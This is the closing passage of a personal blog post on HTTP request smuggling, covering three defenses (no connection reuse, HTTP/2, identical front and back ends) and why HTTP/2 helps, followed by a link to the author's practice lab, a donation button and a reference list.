> We’ve known the harm of HTTP request smuggling, and we will question: how to prevent it? There are three general defenses (not specific to a particular server).
>
> - Disable TCP connection reuse between the proxy server and the back end server.
> - Use the HTTP/2 protocol.
> - The front and back ends use the same server.
>
> Some of the above measures can not solve the problem fundamentally, and there are many shortcomings, such as disabling TCP connection reuse between the proxy server and the back-end server, which will increase the pressure on the back-end server. Using HTTP/2 can’t be promoted under the current network conditions, even if the server supporting HTTP/2 protocol is compatible with HTTP/1.1. In essence, the reason for HTTP request smuggling is not the problem of protocol design, but the problem of different server implementations. I personally think that the best solution is to strictly implement the standards specified in RFC7230-7235, but this is the most difficult to achieve.

However, I have read a lot of attack articles which all did not mention why HTTP/2 can prevent HTTP Smuggling. The original author also mentioned in a sentence.

> Use HTTP/2 for back-end connections, as this protocol prevents ambiguity about the boundaries between requests.

Then I went to check the differences between HTTP/2 and HTTP/1.1. In my opinion, I think that Request multiplexing over a single TCP connection is mainly added to HTTP/2, which means that using HTTP/2 can use a single TCP connection to request resources. This reduces the possibility of TCP connection reuse, even if you can smuggle, you can only hit yourself and the introduction of a new binary framing mechanism also limits this attack. And more imporantly, `Transfer-Encoding: chunk` is canceled in HTTP/2. :P

For details, please refer to [the introduction of HTTP / 2](https://developers.google.com/web/fundamentals/performance/http2##%E6%AF%8F%E4%B8%AA%E6%9D%A5%E6%BA%90%E4%B8%80%E4%B8%AA%E8%BF%9E%E6%8E%A5)

![](https://cdn.zdy.world/gh/zeddyu/zeddyu.github.io///p/help-you-understand-http-smuggling-in-one-article/20200520132137.png)

## Bonus

After this period of study and research, I have also organized some related experiments into a docker environment, which is convenient for everyone to reproduce learning：[HTTP-Smuggling-Lab](https://github.com/ZeddYu/HTTP-Smuggling-Lab)

Now the environment is not much. If you think the lab is useful, plz give me a star. I will continue to add more environments later to facilitate everyone to understand and learn this attack tech. ~~if I have enough time~~

If you think this post helps you, you could buy me a coffee to support my writing.

[![Buy Me A Coffee](https://cdn.buymeacoffee.com/buttons/v2/default-blue.png)](https://www.buymeacoffee.com/Zedd)

## References

[RFC7230](https://tools.ietf.org/html/rfc7230)

[HTTP Desync Attacks: Request Smuggling Reborn](https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn)

[HTTP request smuggling](https://portswigger.net/web-security/request-smuggling)

[regilero’s blog](https://regilero.github.io/tag/Smuggling/)

[Protocol Layer Attack - HTTP Request Smuggling](https://paper.seebug.org/1049/)

[http request smuggling, cause by obfuscating TE header](https://github.com/netty/netty/issues/9571)

[Multiple HTTP Smuggling reports](https://hackerone.com/reports/648434)

[HTTP/2: the difference between HTTP/1.1, benefits and how to use it](https://medium.com/@factoryhr/http-2-the-difference-between-http-1-1-benefits-and-how-to-use-it-38094fa0e95b)
